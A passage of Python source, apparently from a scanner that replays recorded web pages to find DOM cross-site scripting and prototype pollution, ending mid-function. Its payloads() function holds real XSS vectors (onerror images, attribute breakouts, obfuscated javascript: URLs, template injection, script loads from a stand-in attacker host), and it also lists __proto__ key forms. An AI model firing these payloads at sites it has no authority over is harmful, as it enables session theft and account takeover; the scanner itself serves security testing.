"""The hunt: learn what the page asks for, put marks there, see what comes out of the sinks."""
from __future__ import annotations

import dataclasses
import hashlib
import html as htmllib
import json
import re
import sys
import time
from collections import Counter
from dataclasses import dataclass, field
from typing import Callable
from urllib.parse import parse_qsl, quote, urlencode, urljoin, urlsplit, urlunsplit

from . import passive, private
from .capture import PUSHED, CaptureError, Recording
from .cards import CARDS
from .replay import ATTACKER, MARK, Plan, Replayer, Result, is_xml, json_tags, leaves, nested, poisoned, printed, response_key, with_field, xml_fields

TRAPS_PER_RUN = 3000        # Chromium slows sharply above this many getters on one prototype
GUESSES_PER_RUN = 400
SPLITS = 80                 # extra replays spent on finding trapped names that break the page; what is left is reported
QUOTED = re.compile(r"""["'`]([A-Za-z_][\w.-]{1,39})["'`]""")
BEFORE_EQUALS = re.compile(r"""[\]?&"'`/^|(]([A-Za-z_][\w-]{1,39})=""")
WORD = re.compile(r"[.\[{,(]\s*[\"']?([A-Za-z_$][\w$-]{2,40})\b")
LITERAL = re.compile(r"\"([^\"\\\n]{1,60})\"|'([^'\\\n]{1,60})'|`([^`\\$\n]{1,60})`")
# Language files as i18next and its Next.js version ship them: /locales/en/common.json, /i18n/en.json. Only these, because a field
# called "translations", or an API with a language in its address, can hold a user's text.
LANGUAGE = r"(?:[a-z]{2}|fil|haw|yue|ast|ceb|hmn|kab|gsw|ckb)(?:[-_][A-Za-z0-9]{2,4})?"
WORDING = re.compile(rf"(?:^|\.)(?:initialI18nStore|i18nStore)\.|^GET (?!\S*/api/)[^?#]*/(?:locales?|i18n)/(?:{LANGUAGE}/[A-Za-z_-]+(?:[.-][\da-f]{{8,}})?|{LANGUAGE})\.json(?:#|$)")
GAP = re.compile(r"\{\{?[^{}]{1,80}\}\}?|%\{\w+\}|%(?:\d+\$)?[sd@]|(?<![\w:/]):[a-z]\w+\b(?!:)")     # where a sentence takes a name, a title, a number
COOKIE_NAME = re.compile(r"cookies?\w{0,20}(?:\.(?:get|read|getItem|getJSON))?\(\s*[\"']([\w.-]{1,60})[\"']", re.I)
# Reading these through the prototype breaks the language itself (property descriptors, promises).
NEVER = {"get", "set", "value", "writable", "enumerable", "configurable", "then", "toJSON", "toString", "valueOf",
         "constructor", "prototype", "length", "hasOwnProperty", "isPrototypeOf", "propertyIsEnumerable",
         "toLocaleString", "next", "done", "return", "raw", "zqseed", "zqpolluted"}
# Answered with an object, these make a library think it is in Node and leave the page alone.
MODULES = {"module", "exports", "define", "require", "process", "global"}
# Of NEVER, the ones an answer really uses as a field. They can't be trapped, so they are tried one by one.
UNTRAPPED_FIELDS = ("next", "value", "raw", "return")
# Objects that only exist when a page runs inside an app, and names apps commonly give their own.
APP_BRIDGES = {"ReactNativeWebView": "a React Native app", "webkit.messageHandlers": "an iPhone or Mac app", "flutter_inappwebview": "a Flutter app",
               "chrome.webview": "a Windows app (WebView2)", "__TAURI__": "a Tauri app", "__TAURI_INTERNALS__": "a Tauri app", "electronAPI": "an Electron app",
               "Capacitor": "a Capacitor app", "cordova": "a Cordova app"}
APP_OBJECT = re.compile(r"(?:\bwindow\s*\.\s*|\bself\s*\.\s*|(?<![\w$.]))([A-Za-z_$][\w$]{0,60}(?:[Bb]ridge|Interface)|(?:[A-Za-z_$][\w$]{0,60})?(?:Android|[Nn]ativeApp|NativeHost)[\w$]*)\s*(?:\?\.|\.)\s*[A-Za-z_$][\w$]*\s*(?:\?\.)?\(")
DECIDES = re.compile(r"_*(type|typename|kind|event|action|op|cmd|command|method|topic|channel|state|status|mode|variant|role|locale|lang|t|e)", re.I)
TEXTY = re.compile(r"name|title|desc|bio|about|text|html|content|body|message|comment|label|caption|note|summary|tag|status|reason|headline|subject", re.I)
SINKY = re.compile(r"html|src|href|url|template|content|text|script|callback|title|body|icon|image|link|code|render|sanitiz", re.I)
STEP = {"runs": 0, "csp": 1, "raw": 2, "reaches": 3, "cleaned": 4, "crash": 4, "told": 5, "lead": 5, "saved": 6, "inside": 7, "encoded": 8, "escaped": 9}


@dataclass
class Source:
    """One place an attacker's text could enter, and how to put text there."""
    niche: str
    label: str
    put: Callable[[Plan, str, bool], None]
    mark: str = ""
    note: dict = field(default_factory=dict)


WHERE_FROM = re.compile(r"(?:utm_\w+|gclid|fbclid|msclkid|dclid|yclid|_ga|_gl|mc_[ce]id)=|[^=]+=summerdeal$", re.I)     # says nothing about which page it is


@dataclass
class Signal:
    niche: str
    title: str
    status: str
    where: str
    source: str = ""
    sink: str = ""
    evidence: dict = field(default_factory=dict)
    combines: list[str] = field(default_factory=list)
    poc: str | None = None

    @property
    def id(self) -> str:
        # Worked out from the cleaned text, so it is the same before and after the report is written. ?page=admin is another
        # page than ?page=profile, so the query counts, but not the value of the parameter this is about.
        parts = urlsplit(private.link(self.where))
        query = re.sub(r"\d+", "N", "&".join(sorted(pair for pair in parts.query.split("&") if pair and not WHERE_FROM.match(pair)
                                                    and not self.source.startswith(f"?{pair.partition('=')[0]}="))))
        path = re.sub(r"\d+", "N", parts.path + (parts.fragment.split("?")[0] if parts.fragment[:1] in ("/", "!") else ""))
        source = self.source
        if self.evidence.get("strings"):        # one entry for many strings: which one it shows doesn't matter, what gets through does
            source = " ".join([self.status, *(f"{t}:{','.join(sorted(names))}" for t, names in sorted((self.evidence.get("survives") or {}).items()))])
        return hashlib.sha256(private.steady(private.text(f"{self.niche}|{parts.hostname}{path}{'?' if query else ''}{query}|{source}|{self.sink}")).encode()).hexdigest()[:8]


@dataclass
class Hit:
    source: Source
    kind: str
    sink: str
    html: str
    event: dict
    won: str = ""           # the payload that ran


@dataclass
class Writer:
    """One way to set a name on Object.prototype, whatever door it comes through."""
    how: str
    put: Callable[[Plan, str, str], None]
    event: dict
    needs: str = "one-click"
    numeric: bool = False
    also: list[str] = field(default_factory=list)
    note: dict = field(default_factory=dict)


LIBRARY = re.compile(r"jquery|bootstrap|react|angular|vue|lodash|polyfill|vendor|moment|swiper|slick|gsap|core-js|webpack-runtime", re.I)
LISTY = {"map", "forEach", "filter", "reduce", "find", "some", "every", "slice", "join", "concat", "flatMap", "entries", "sort", "push"}
SANDBOXED = ("script here has no origin. It reads and changes this page as the signed-in visitor sees it, tokens in the page too, but it gets no cookies "
             "or storage, and the site's API won't answer it like its own page. Show what the page itself gives away")
SEATS = ("stranger", "opener", "parent", "top", "frame", "sandbox")     # who sent the message, easiest for an attacker first
FORMS = ("__proto__[NAME]", "__proto__.NAME", "constructor[prototype][NAME]", "constructor.prototype.NAME")


# Characters a browser leaves alone in each part of an address, so the page sees what an attacker would type.
KEEP = {"query": "()*!,;:@/$'", "hash": "()*!,;:@/$'&=+?%{}[]|\\^~", "path": "()*!,;:@$'&=+~|"}
TLD = r"(?:com|net|org|io|co|app|dev|ai|cloud|tv|gg|me|xyz|shop|site|info|biz|edu|gov|example|test|co\.\w\w)"


def spelled_name(shape: str, name: str) -> str:
    """One way to write a prototype key, for this option: ``a.b`` is ``[a][b]`` in the bracket forms."""
    return shape.replace("[NAME]", "[" + name.replace(".", "][") + "]").replace("NAME", name)


def top(stack: str) -> str:
    """The line of code on top, without the query string."""
    line = (stack or "").split("\n")[0].strip()
    return re.sub(r"(https?://[^\s?#)]*)[?#][^\s)]*?(:\d+:\d+)", r"\1\2", line)


def place_of(e: dict) -> tuple[str, str]:
    """The line of code that wrote it, and where to."""
    return e["name"], top(e.get("stack", ""))


def fired(got: Result, mark: str) -> str:
    """When our script ran: "load" is all by itself, which is worth more than "click on ..."."""
    e = next((e for e in got.of("exec") if e["mark"] == mark), None)
    return "" if e is None else f"click on {e['press']}" if e["stage"] == "click" and e.get("press") else e["stage"]


def shape_of(message: str) -> str:
    """An error message without our marks or the names in quotes, so the same failure compares equal."""
    return re.sub(r"'[^']{0,60}'|\"[^\"]{0,60}\"|zq\w+(?:<zqi[^>]*>?|<z\w*)?", "*", message)


def payloads(kind: str, mark: str, quote: str = "") -> list[str]:
    run = f"__nxexec('{mark}')"
    if kind == "attr":          # end the attribute and add our own. A hidden field can't have focus, but it can still have a style
        bare = f"__nxexec(/{mark}/)"
        if quote.strip():
            return [f"{mark}{quote}tabindex={quote}1{quote}autofocus={quote}{quote}onfocus={quote}{bare}//",
                    f"{mark}{quote}style={quote}display:block;content-visibility:auto{quote}oncontentvisibilityautostatechange={quote}{bare}//",
                    f"{mark}{quote}/contenteditable/autofocus/onfocus={bare}//"]
        return [f"{mark}{gap}tabindex=1{gap}autofocus{gap}onfocus={bare}//" for gap in (" ", "\x0c")] + ([f"{mark}/contenteditable/autofocus/onfocus={bare}//"] if quote else [])
    if kind == "html":
        return [f"{mark}<img src=x onerror={run}>", f"{mark}\"'></script></textarea></title></style><img src=x onerror={run}>",
                f"{mark}<b title=\"</textarea></title></style></xmp></noscript></iframe><img src=x onerror={run}>\">x</b>",
                f"{mark}<b title=\"https://{ATTACKER}/contenteditable/autofocus/onfocus={run}//\">x</b>",
                f"{mark}&lt;img src=x onerror={run}&gt;"]        # for code that reads text back out of cleaned HTML
    if kind == "url":
        # Browsers skip control characters in front, case, and tabs inside the word. Checks for "javascript:" often don't.
        return [f"javascript:{run}//{mark}", f"\x01jAva\tscRipt:{run}//{mark}"]
    if kind == "script-url":
        return [f"https://{ATTACKER}/{mark}.js", f"//{ATTACKER}/{mark}.js", f".{ATTACKER}/{mark}.js", f"@{ATTACKER}/{mark}.js", f"data:text/javascript,{run}", f"https://{ATTACKER}/{mark}/"]
    if kind == "js":
        # Addresses encode some quotes and not others, so say the same thing three ways.
        bare, tick = f"__nxexec(/{mark}/)", f"__nxexec(`{mark}`)"
        return [run, bare, tick, *(p for r in (bare, tick) for p in (f"'-{r}-'", f"\"-{r}-\"", f"';{r};//", f"\";{r};//", f");{r};//")), f"`-{bare}-`",
                f"{run}//", f";{run}//", f"={run}//", f"text:{run}",       # between a fixed start and end, and as one entry of an object
                f"\n{run}//"]       # behind a // on the same line, like the one in a whole address that is run as code
    if kind == "template":
        return [f"{mark}{{{{constructor.constructor(\"{run}\")()}}}}", f"{mark}{{{{$on.constructor(\"{run}\")()}}}}"]
    return []


class Hunt:
    def __init__(self, rec: Recording, replayer: Replayer, *, say=lambda s: print(s, file=sys.stderr), inside: bool = False):
        self.rec, self.rp, self.say = rec, replayer, say
        self.inside = inside            # this page is a frame of the one being hunted
        self.frames_missed: list[str] = []
        self.floods: set[str] = set()
        self.fired: dict[tuple[str, str], str] = {}         # source and payload -> when it ran
        self.asked: dict[tuple[str, bool], tuple[str | None, list[dict]]] = {}     # HTML payloads already tried on many strings at once
        self.kept: dict[str, dict[str, list[str]]] = {}     # by mark: the tags and attributes the page's cleaner lets through
        self.places: dict[str, set] = {}                    # by mark: the lines of code that wrote it
        self.crowded: dict[str, set] = {}                   # the ones among those that write it in one piece with other text
        self.named_seen: set[str] = set()           # of the functions the tester named, the ones this page has
        self.fragile: set[str] = set()              # names that break the page just by existing: "json" in answers
        self.splits = 0
        self.trap_trouble: set[str] = set()
        self.lock: dict | None = None               # where the page stops anyone adding names to Object.prototype
        self.locked: dict[str, dict] = {}           # parsers that would pollute if it didn't
        # "#/settings" is a view of its own. Every link we build stays on it, or we would be testing the home page.
        bare, _, self.fragment = rec.url.partition("#")
        self.routed = bool(re.match(r"[!/?]", self.fragment) or "=" in self.fragment)
        self.where = rec.url if self.fragment[:1] in ("/", "!") else bare
        self.host = urlsplit(rec.url).hostname or ""
        self.signals: dict[str, Signal] = {}
        self.sources: dict[str, Source] = {}
        self.hits: dict[tuple, Hit] = {}
        self.learned: dict[str, dict[str, dict]] = {}
        self.handlers: dict[int, dict] = {}
        self.writers: list[Writer] = []
        self.judged: set[tuple] = set()
        self.not_run: list[str] = []
        self.unstable: list[str] = []
        self.failed: Counter = Counter()
        self.unanswered: Counter = Counter()
        self.stats: dict = {}
        self.base = Result()
        self._n = Counter()

    # ------------------------------------------------------------------ plumbing
    def source(self, letter: str, niche: str, label: str, put, **note) -> Source:
        self._n[letter] += 1
        s = Source(niche, label, put, f"zq{letter}{self._n[letter]}x", note)
        self.sources[s.mark] = s
        return s

    @staticmethod
    def tag(s: Source, template: bool = False) -> str:
        return s.mark + ("{{191*7}}" if template else "") + f"<zqi id={s.mark}>"

    async def go(self, plan: Plan) -> Result:
        got = await self.rp.run(plan)
        if got.failed:
            self.failed[got.failed] += 1
        for e in got.of("learn"):
            self.learned.setdefault(e["what"], {}).setdefault(e["name"], e)
        for e in got.of("lock"):
            self.lock = self.lock or e
        for e in got.of("locked"):
            self.locked.setdefault(e["stack"].split("\n")[0], e)
        self.named_seen.update(e["name"] for e in got.of("named"))
        for e in got.of("eval-flood"):
            self.floods.add(e["at"])
        for e in got.of("handler"):
            self.handlers.setdefault(e["index"], e)
        return got

    def fresh_errors(self, got: Result, control: Result | None = None) -> list[dict]:
        """Errors this run has that a run with nothing interesting planted does not."""
        known = {shape_of(e["message"]) for run in (self.base, control) if run for e in run.of("error")}
        return [e for e in got.of("error") if shape_of(e["message"]) not in known]

    def healthy(self, got: Result, control: Result | None = None) -> bool:
        if got.failed or not got.final:
            return False
        usual = (control if control and control.final else self.base).final["nodes"]
        return got.final["nodes"] >= 0.6 * min(usual, self.base.final["nodes"]) and not self.fresh_errors(got, control)

    def guilty(self, group: list[Source], got: Result, control: Result | None = None) -> list[Source]:
        """The sources new errors point at: named in the message, or read just before it was thrown."""
        fresh = self.fresh_errors(got, control)
        marks = {m for e in fresh for m in MARK.findall(e["message"])}
        read = {e.get("after") for e in fresh} - {None}
        return [s for s in group if s.mark in marks or (s.niche == "proto-gadget" and s.label in read)]

    def note(self, got: Result) -> None:
        """Turn what one replay saw into hits."""
        for e in got.of("sink"):
            s = self.sources.get(e["mark"])
            if s:
                if not e.get("spot"):
                    self.places.setdefault(s.mark, set()).add(place_of(e))
                    if e.get("among"):
                        self.crowded.setdefault(s.mark, set()).add(self.line_of(place_of(e)))
                kind = "template" if e.get("template") else e["kind"]
                key = (s.mark, kind, e["name"])
                old = self.hits.get(key)
                if old is None or STEP.get(e["html"], 4) < STEP.get(old.html, 4) or (e.get("edited") and not old.event.get("edited")):
                    self.hits[key] = Hit(s, kind, e["name"], e["html"], e)
        for m in got.final.get("math", []):
            if m in self.sources:
                self.hits.setdefault((m, "template", "page text"), Hit(self.sources[m], "template", "page text", "raw", {"near": "{{191*7}} came out as 1337", "stack": ""}))
        for e in got.of("ask"):
            if e["mark"] in self.sources:
                self.hits.setdefault((e["mark"], "request", e["how"]), Hit(self.sources[e["mark"]], "request", e["how"], "reaches", {"near": e["url"], "stack": e["stack"], "url": e["url"], "host": True}))
        for r in got.requests:
            s = self.sources.get(r["mark"])
            if not s:
                continue
            if r["where"] == "header":
                self.hits.setdefault((s.mark, "header", r["method"]), Hit(s, "header", r["method"], "reaches", {"near": r["url"], "stack": ""}))
            elif r["where"] == "path" and s.label.startswith("path segment") and r["type"] == "script":
                continue            # the browser itself looks up "app.js" next to the page's address
            elif r["where"] == "path" and r["type"] in ("fetch", "xhr", "ping"):
                self.hits.setdefault((s.mark, "request", r["method"]), Hit(s, "request", r["method"], "reaches", {"near": r["url"], "stack": "", **r}))
            elif r["type"] == "script" and r["where"] in ("host", "path"):
                self.hits.setdefault((s.mark, "script-url", "script request"), Hit(s, "script-url", "script request", "reaches", {"near": r["url"], "stack": ""}))

    async def sweep(self, what: str, sources: list[Source], *, chunk: int, split: bool = True, twice: bool = True,
                    control: Callable[[Plan], None] | None = None, base: Callable[[], Plan] = lambda: Plan(click=True)) -> None:
        """Try many sources per replay, pressing everything. If that breaks the page, split until the culprit is alone.

        ``control`` plants something harmless the same way. Whatever that upsets is not any one source's fault.
        """
        if not sources:
            return
        import asyncio
        marks, queue, ran, began = {s.mark for s in sources}, [sources[i:i + chunk] for i in range(0, len(sources), chunk)], 0, time.time()

        async def one(group):
            nonlocal ran
            plan = base()
            for s in group:
                s.put(plan, self.tag(s, s.niche == "url-value"), False)
            got = await self.go(plan)
            ran += 1
            self.note(got)
            if self.healthy(got, usual):
                return
            named = self.guilty(group, got, usual)
            if len(group) == 1 or not split:
                self.unstable += [f"{what}: {s.label}" for s in group]
                return
            if named:
                # Errors name their cause. Blamed in two different groups means it breaks the page
                # wherever it is read; anything it reached before that has been noted already.
                for s in named:
                    if s.mark in blamed:
                        self.unstable.append(f"{what}: {s.label}")
                    else:
                        blamed.add(s.mark)
                        again.append(s)
                rest = [s for s in group if s not in named]
                if rest:
                    await one(rest)
                return
            await asyncio.gather(one(group[:len(group) // 2]), one(group[len(group) // 2:]))
        usual = None
        if control:
            harmless = base()
            control(harmless)
            usual = await self.go(harmless)
        blamed: set[str] = set()
        again: list[Source] = []
        await asyncio.gather(*(one(g) for g in queue))
        while again:
            batch, again[:] = list(again), []
            await asyncio.gather(*(one(batch[i:i + chunk]) for i in range(0, len(batch), chunk)))
        # One value can quietly switch off the code that uses another: "disabled" hides "banner". So whatever stayed
        # silent gets a second go in other company, or alone when there are few.
        reached, broken = {k[0] for k in self.hits}, set(self.unstable)
        silent = [s for s in sources if s.mark not in reached and f"{what}: {s.label}" not in broken]
        if twice and split and chunk > 1 and len(sources) > 1 and silent:
            groups = max(min(len(silent), 12), -(-len(silent) // chunk))

            async def once_more(group):
                nonlocal ran
                plan = base()
                for s in group:
                    s.put(plan, self.tag(s, s.niche == "url-value"), False)
                self.note(await self.go(plan))
                ran += 1
            await asyncio.gather(*(once_more(silent[i::groups]) for i in range(groups)))
        self.say(f"  {what:<34} {len(sources):>5} tried  {ran:>3} replays  {sum(k[0] in marks for k in self.hits):>3} reached a sink  {time.time() - began:4.0f}s")

    # ------------------------------------------------------------------ learning
    def words(self) -> list[str]:
        """Property names used anywhere in the page's code. Shortened names (1-2 letters) are skipped."""
        found = Counter()
        for body in [self.rec.document.text, *self.rec.scripts().values()]:
            found.update(WORD.findall(body))
        return [w for w, _ in found.most_common() if w not in NEVER and w not in self.fragile and re.fullmatch(r"[A-Za-z_$][\w$]*", w)]

    async def trapped(self, make: Callable[[list[str]], Plan], words: list[str], control: Result) -> list[Result]:
        """Replay with a trap on every word. A trap makes ``"json" in answers`` true, and one such word can stop the
        page and hide everything after it. So when a run goes wrong, find the words that did it and leave them out."""
        import asyncio

        def trouble(got: Result) -> str | None:
            return got.failed or next((shape_of(e["message"]) for e in self.fresh_errors(got, control)), None)

        async def narrow(part: list[str], why: str) -> list[str]:
            if len(part) < 2:
                return part
            size = -(-len(part) // 4)
            parts = [part[i:i + size] for i in range(0, len(part), size)]
            self.splits += len(parts)
            if self.splits > SPLITS:
                return []
            got = await asyncio.gather(*(self.go(make(p)) for p in parts))
            found = await asyncio.gather(*(narrow(p, why) for p, g in zip(parts, got) if trouble(g) == why))
            return [w for f in found for w in f]

        async def one(part: list[str]) -> list[Result]:
            got = await self.go(make(part))
            why = trouble(got)
            if not why or not part:     # with nothing trapped, the link itself upset the page
                return [got]
            found = await narrow(part, why) if self.splits < SPLITS else []
            if not found:       # several words together, or the page is just unsteady
                self.trap_trouble.add(why)
                return [got]
            self.fragile.update(found)
            return [got, *await one([w for w in part if w not in self.fragile])]
        runs = await asyncio.gather(*(one(words[i:i + TRAPS_PER_RUN]) for i in range(0, len(words) or 1, TRAPS_PER_RUN)))
        return [g for r in runs for g in r]

    async def learn(self) -> None:
        import asyncio
        self.base = await self.go(Plan(click=True))
        if self.base.failed or not self.base.final.get("nodes"):
            raise RuntimeError(f"the recording does not replay: {self.base.failed or 'the page came out empty'}")
        self.unanswered.update(set(self.base.unanswered))   # later runs miss requests we caused ourselves
        every, seeds = self.words(), self.links_with({"zqseed": "zqseed"})
        for seed in seeds:
            await self.trapped(lambda t, seed=seed: Plan(url=seed, traps=t, click=True), self.words(), self.base)
        words = self.words()        # without the ones that broke it
        # One name that upsets the page hides what would have been read after it, and which one wins the race changes from
        # run to run. Smaller groups, cut the other way, find what that hid.
        # The names that sound like a sink matter most, so they get groups of their own.
        if len(words) > 1:
            sinky = [w for w in words if SINKY.search(w) or re.search(r"style|css|class|action|^on[A-Z]|handler|init|config", w, re.I)] if len(words) > 200 else []
            again = [part[i::8] for part in (words, sinky) for i in range(8)]
            await asyncio.gather(*(self.go(Plan(url=seeds[0], traps=group, click=True)) for group in again if group))
        runs = [(seed, words[i:i + TRAPS_PER_RUN]) for i in range(0, len(words) or 1, TRAPS_PER_RUN) for seed in seeds]
        got = await self.invent(runs)
        self.stats.update(words=len(every), trap_runs=len(runs), trap_failures=sum(bool(g.failed) for g in got),
                          clicks=self.base.final.get("clicks", {}))
        self.stats["learned"] = {k: len(v) for k, v in sorted(self.learned.items())}
        self.say(f"  learned what the page asks for    {', '.join(f'{v} {k}s' for k, v in self.stats['learned'].items()) or 'nothing'}")

    async def invent(self, runs: list[tuple[str, list[str]]]) -> list[Result]:
        """Work out what the calls nobody recorded should answer, from the fields the code asks for."""
        import asyncio
        all_runs: list[Result] = []
        known = -1
        while len(self.learned.get("answer", {})) > known and len(all_runs) < 5 * len(runs):
            known = len(self.learned.get("answer", {}))
            if not known:
                break
            self.rp.invented = self.answers(guess=True)
            all_runs += await asyncio.gather(*(self.go(Plan(url=seed, traps=t, click=True)) for seed, t in runs))
        self.rp.invented = self.answers(guess=False)
        if known > 0:
            self.base = await self.go(Plan(click=True))
            if self.base.of("error"):       # leaving a field out may be what breaks it; keep whichever answer upsets the page less
                plain, self.rp.invented = self.rp.invented, self.answers(guess=True)
                fuller = await self.go(Plan(click=True))
                if not fuller.failed and len(fuller.of("error")) < len(self.base.of("error")):
                    self.base = fuller
                else:
                    self.rp.invented = plain
            self.stats["invented_answers"] = {k: sorted(p for p in v if p) for k, v in self.fields_read().items()}
        return all_runs

    def fields_read(self) -> dict[str, set[str]]:
        """Endpoint -> paths the code read from our blank answers. Array methods mean the parent is a list."""
        out: dict[str, set[str]] = {}
        lists: dict[str, set[str]] = {}
        for full in self.learned.get("answer", {}):
            if full.startswith("steered|"):
                continue            # the answer to a request we sent elsewhere ourselves
            key, _, path = full.partition("|")
            parent, _, name = path.rpartition(".")
            if name in LISTY:
                lists.setdefault(key, set()).add(parent)
            else:
                out.setdefault(key, set()).add(path)
        for key, parents in lists.items():
            for p in sorted(parents - {""}, key=len):
                out[key] = {x for x in out.get(key, set()) if x != p} | {p + "[]"}
        return out

    def answers(self, *, guess: bool) -> dict[str, object]:
        """Blank answers in the shape seen so far. ``guess`` also tries every plain field as an object."""
        out = {}
        for key, paths in self.fields_read().items():
            def blank(at: str):
                value: dict = {"zqblank": f"{key}|{at}"}
                names = sorted({p[len(at):].split(".")[0] for p in paths if p.startswith(at) and p != at})
                for n in names:
                    inner = any(p.startswith(f"{at}{n}.") for p in paths)
                    if n.endswith("[]"):
                        value[n[:-2]] = [blank(f"{at}{n}.")]
                    elif inner and not any(x == n + "[]" for x in names):
                        value[n] = blank(f"{at}{n}.")
                    elif guess and n + "[]" not in names:
                        # Works as an object and in a counting loop, so either use shows itself.
                        value[n] = {"zqblank": f"{key}|{at}{n}.", "length": 1, "0": {"zqblank": f"{key}|{at}{n}[]."}}
                return value
            out[key] = blank("")
        return out

    def quoted_names(self) -> list[str]:
        """Every word the code has in quotes or in front of an equals sign inside a string or pattern."""
        known = {*self.learned.get("param", {}), *dict(parse_qsl(urlsplit(self.rec.url).query)), "zqseed", "zqpolluted", "zqcalm"}
        found = Counter()
        for body in [self.rec.document.text, *self.rec.scripts().values()]:
            found.update(QUOTED.findall(body))
            found.update(BEFORE_EQUALS.findall(body))
        return [n for n, _ in found.most_common() if n not in known and n not in NEVER]

    async def guess_names(self) -> None:
        """Try all those words as parameters. Offline that is free, and it finds the ones a hand-written parser reads."""
        import asyncio
        names, ran, began, before = self.quoted_names(), 0, time.time(), len(self.learned.get("param", {}))
        ways = len(self.links_with({}))
        calm = [await self.go(Plan(url=u, click=True)) for u in self.links_with({"zqcalm": "zqcalm"})]

        async def one(group: list[str], way: int):
            nonlocal ran
            usual = calm[way]
            marks = {f"zqu{i}x": n for i, n in enumerate(group)}
            pairs = {n: m for m, n in marks.items()}
            got = await self.go(Plan(url=self.links_with(pairs)[way], click=True))
            ran += 1
            for e in got.of("sink"):
                if e["mark"] in marks and f"{marks[e['mark']]}={e['mark']}" not in e["near"]:      # that is the whole query copied, not this value
                    self.learned.setdefault("param", {}).setdefault(marks[e["mark"]], {"t": "learn", "what": "param", "name": marks[e["mark"]], "guessed": True})
            if self.healthy(got, usual):
                return
            if len(group) <= GUESSES_PER_RUN // 16:
                self.unstable.append(f"guessed parameter names: one of {', '.join(group[:6])} and {max(0, len(group) - 6)} more")
                return
            await asyncio.gather(one(group[:len(group) // 2], way), one(group[len(group) // 2:], way))
        await asyncio.gather(*(one(names[i:i + GUESSES_PER_RUN], way) for i in range(0, len(names), GUESSES_PER_RUN) for way in range(ways)))
        self.stats["guessed_names"] = len(names)
        self.say(f"  {'every word in the code, as a name':<34} {len(names):>5} tried  {ran:>3} replays  {len(self.learned.get('param', {})) - before:>3} are parameters  {time.time() - began:4.0f}s")

    # ------------------------------------------------------------------ places to put text
    def link(self, params: dict[str, str] | None = None, path: str | None = None) -> str:
        """This page's own address, on the same view, with some query parameters added."""
        p = urlsplit(self.rec.url)
        query = {**dict(parse_qsl(p.query, keep_blank_values=True)), **(params or {})}
        return urlunsplit((p.scheme, p.netloc, path if path is not None else p.path, urlencode(query, quote_via=quote), "")) + ("#" + self.fragment if self.fragment else "")

    def in_hash(self, url: str, pair: str) -> str:
        """``pair`` added to the hash, behind the view's own route when there is one."""
        bare, _, tail = url.partition("#")
        if tail == self.fragment and not self.routed:
            tail = ""       # a plain anchor names no view worth keeping
        return f"{bare}#{tail}{'' if not tail else '&' if '=' in tail or '?' in tail else '?'}{pair}"

    def links_with(self, pairs: dict[str, str]) -> list[str]:
        """Links that carry these pairs in the query and in the hash. On a view with a hash of its own that takes two,
        because a router that compares the whole hash won't open the view once something is added to it."""
        if not self.fragment:
            return [self.in_hash(self.link(pairs), urlencode(pairs))]
        return [self.link(pairs), self.in_hash(self.link(), urlencode(pairs))]

    def spelled(self, lead: str, text: str) -> str:
        """A link whose hash or query is exactly ``lead`` and ``text``, for parsers that take the whole thing apart."""
        bare, hash_, tail = self.link().partition("#")
        return f"{bare}{'&' if '?' in bare else '?'}{text}{hash_}{tail}" if lead == "?" else f"{bare}{lead}{text}"

    def url_sources(self) -> list[tuple[str, list[Source], int]]:
        names = [*self.learned.get("param", {}), *dict(parse_qsl(urlsplit(self.rec.url).query))]
        names = [n for n in dict.fromkeys(names) if n not in ("zqseed", "zqpolluted", "7331")]
        hidden = {n for n in names if n not in self.rec.url and not any(n + "=" in e.url for e in self.rec.entries)}

        def in_query(name):
            def put(plan, text, _replace):
                at = urlsplit(plan.url or self.link())
                q = {**dict(parse_qsl(at.query, keep_blank_values=True)), name: text}
                plan.url = urlunsplit((at.scheme, at.netloc, at.path, urlencode(q, quote_via=quote, safe=KEEP["query"]), at.fragment))
            return put

        def in_hash(name):
            def put(plan, text, _replace):
                plan.url = self.in_hash(plan.url or self.link(), f"{name}={quote(text, safe=KEEP['query'])}")
            return put

        def tail(lead):
            def put(plan, text, _replace):
                plan.url = urlunsplit((*urlsplit(self.link())[:3], "", "")) + lead + quote(text, safe=KEEP["hash"]) + ("#" + self.fragment if lead == "?" and self.fragment else "")
            return put

        def segment(i):
            def put(plan, text, _replace):
                parts = urlsplit(self.rec.url).path.split("/")
                parts[i] = quote(text, safe=KEEP["path"])
                plan.url = self.link(path="/".join(parts))
            return put

        def view(i):        # the same for "#/item/42"
            def put(plan, text, _replace):
                route, mark, rest = self.fragment.partition("?")
                parts = route.split("/")
                parts[i] = quote(text, safe=KEEP["path"])
                plan.url = f"{self.link().partition('#')[0]}#{'/'.join(parts)}{mark}{rest}"
            return put
        query = [self.source("q", "url-value", f"?{n}=", in_query(n), hidden=n in hidden) for n in names]
        in_tail = [self.source("h", "url-value", f"#{n}=", in_hash(n), hidden=n in hidden) for n in names]
        whole = [self.source("h", "url-value", label, tail(lead)) for label, lead in (("#...", "#"), ("#/...", "#/"), ("?...", "?"))]
        parts = urlsplit(self.rec.url).path.split("/")
        path = [self.source("p", "url-value", f"path segment {i} ({parts[i][:40]})", segment(i)) for i in range(1, len(parts)) if parts[i]]
        route = self.fragment.split("?")[0].split("/") if self.fragment[:1] in ("/", "!") else []
        path += [self.source("h", "url-value", f"#{'/'.join([*route[:i], 'VALUE', *route[i + 1:]])}", view(i)) for i in range(1, len(route)) if route[i]]
        echoed, taken = [], set()
        html = self.rec.document.text
        for n, value in parse_qsl(urlsplit(self.rec.url).query):
            if len(value) < 5 or value in taken or not printed(html, value):
                continue
            taken.add(value)

            def put(plan, text, _replace, n=n, value=value):
                plan.echo[value] = text
                plan.link = self.link({n: text})
            echoed.append(self.source("e", "url-value", f"?{n}= as the server prints it", put, echo=n))
        return [("query parameters", query, 40), ("hash parameters", in_tail, 40), ("whole hash or query", whole, 1), ("path segments", path, 1),
                ("values the server prints", echoed, 1)]

    def field_sources(self) -> tuple[list[Source], list[Source], list[Source], list[Source]]:
        """Every string the server sent: free text, then ids and enums, then the ones that pick a branch, then the site's own wording.

        Changing ``type`` sends the page down another path without any error, so it is never
        changed together with the fields that path would have drawn.
        """
        first, rest, picks, wording, seen = [], [], [], [], set()
        bodies = [(response_key(e), e.json()) for e in self.rec.entries if e.body and "javascript" not in e.mime]
        for key, data in [*bodies, *json_tags(self.rec.document.text)]:
            if data is None:
                continue
            for path, value in leaves(data):
                push = key.split(" ")[0] in PUSHED
                if (key, path) in seen or not path or push and not path.startswith("[].data"):
                    continue
                seen.add((key, path))

                def put(plan, text, replace, at=(key, path)):
                    plan.fields[at] = text
                    plan.replace = plan.replace or replace
                name = path.rsplit(".", 1)[-1]
                shown = path.removeprefix("[].data").removeprefix(".") or "the whole message" if push else path
